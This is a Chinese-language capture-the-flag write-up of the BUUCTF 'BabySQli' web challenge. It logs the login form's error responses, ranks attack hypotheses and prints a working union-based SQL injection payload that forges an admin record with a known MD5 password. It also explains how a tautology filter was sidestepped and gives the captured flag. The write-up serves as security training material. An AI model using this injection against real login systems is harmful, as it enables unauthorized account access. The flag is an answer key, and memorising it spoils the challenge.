# [GXYCTF2019] BabySQli · union 造一条管理员记录

- 日期：2026-11-12（连刷 20 题 · 第 25 题）
- 方向：Web / SQL 注入（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{0f0ac8d5-d7c4-4c3f-a583-6489358761ae}`

## 信号

登录框 `search.php`（`name`/`pw`）：

| 输入 | 响应 |
|---|---|
| `1` | `wrong user!` |
| `admin` | `wrong pass!`（说明 admin 存在） |
| `1'` | 明文 MySQL 语法错误 |
| `1' or 1=1#` | `do not hack me!`（反注入检测） |
| `1' union select 1#` / `1,2#` | `The used SELECT statements have a different number of columns` |
| `1' union select 1,2,3#` | `wrong user!`（列数对了） |

## 假设与排序

- **H1**：union 造记录——列数已知 3，直接把「admin + 已知 md5」塞进去 → 用对应明文登录。
- **H2**：`or 1=1` 恒真 → 命中反注入检测，排除。
- **H3**：爆库读密码 hash → 需要多步且 hash 未必能破，成本高于直接造记录。

## 验证

```
name = 1' union select 1,'admin','202cb962ac59075b964b07152d234b70'#
pw   = 123          (md5("123") = 202cb962ac59075b964b07152d234b70)
-> CTF2{0f0ac8d5-d7c4-4c3f-a583-6489358761ae}
```

列顺序是 `(id, name, password)`；把 `'admin'` 放第一列会返回 `wrong user!`，说明程序取的是第 2 列当用户名。

## 突破口

不需要知道真实密码。union 让我**自己定义一条记录**，密码字段填"我已知明文的 md5"，登录逻辑自然通过。判据是三种错误文案的差异：`wrong user` / `wrong pass` / 列数错误，正好对应"用户没查到 / 查到了但密码不对 / 语句结构不对"。

## 陷阱

- 先试 `1' or 1=1#` 会被 `do not hack me!` 挡，说明有**针对恒真的检测**；union 不在检测范围内。
- 列顺序必须试出来：`(1,'admin',md5)` 成，`('admin',1,md5)` 不成——别默认第一列就是用户名。
